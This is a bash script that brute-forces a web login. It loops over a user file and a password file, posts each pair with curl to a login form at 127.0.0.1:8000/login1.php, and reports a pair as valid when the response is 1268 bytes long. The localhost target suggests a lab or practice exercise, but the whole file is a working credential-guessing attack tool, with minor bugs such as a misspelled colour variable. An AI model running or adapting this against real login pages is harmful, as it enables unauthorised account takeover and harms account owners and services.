#!/usr/bin/env bash

greenColour="\e[0;32m\033[1m"
endColour="\033[0m\e[0m"
redColour="\e[0;31m\033[1m"
blueColour="\e[0;34m\033[1m"
yellowColour="\e[0;33m\033[1m"
purpleColour="\e[0;35m\033[1m"
turquoiseColour="\e[0;36m\033[1m"
grayColour="\e[0;37m\033[1m"

function ctrl_c(){
  echo -e "\n\t[!] Exiting.."
  tput cnorm; exit 1
}

trap ctrl_c SIGINT

function help_pannel(){
  figlet "Enum User" | lolcat -f | boxes -d tex-box
  echo -e "\n${greenColour}--------------------${endCoolour} ${blueColour}Printing help${endColour} ${greenColour}--------------------${endColour}"
  echo -e "\n\t${purpleColour}----------${endCoolour} ${blueColour}Needed files${endColour} ${purpleColour}----------${endColour}"
  echo -e "\n\t${turquoiseColour}[+]${endColour}${redColour} -p/--password_file${endColour} - ${yellowColour}Usage:${endColour} ${purpleColour}-p passwords.txt (You must have separated each password by line breaks)${endColour}"
  echo -e "\t${turquoiseColour}[+]${endColour}${redColour} -u/--users_file${endColour} - ${yellowColour}Usage:${endColour} ${purpleColour}-us users.txt (You must have separated each user by line breaks)${endColour}"
}

#curl -Ls -d 'uid=bob&password=password' 'http://127.0.0.1:8000/login1.php?msg=1' | wc -c

function enumerate_users(){

  help_pannel
  echo -e "\n\t${turquoiseColour}---------- Data ----------${endColour}\n"

  user_file="$2"
  password_file="$1"
  # Checking avaibale files
  if [[ -n $password_file && -n $user_file ]]; then
    if [[ -f $password_file && -f $user_file ]]; then
      while IFS= read -r user; do
        while IFS= read -r password; do
          request=$(curl -Ls -d "uid=$user&password=$password" 'http://127.0.0.1:8000/login1.php?msg=1' | wc -c)
          if [[ $request -eq 1268 ]]; then
            echo -e "\t${greenColour}[+]${endColour}${blueColour} User: $user${endColour} - ${yellowColour}Password: $password${endColour}"
            break
          fi
        done < "$password_file"
      done < "$user_file"
    else
      help_pannel
      echo -e "\n\n${redColour}-------------------- Error --------------------${endColour}"
      echo -e "\n\t${redColour}[!] Files must exists${endColour}"
      exit 1
    fi
  else
    echo -e "\n${redColour}[!] You should provide to arguments${endColour}\n"
    help_pannel
    exit 1
  fi

}

declare -i counter=0

while getopts "p:u:h" arg; do
  case $arg in
    p) passwords_to_check=$OPTARG; let counter+=2;;
    u) users_to_check=$OPTARG; let counter+=2;;
    h);;
  esac
done

if [[ $counter -eq 4 ]]; then
  enumerate_users $passwords_to_check $users_to_check
else
  help_pannel
fi
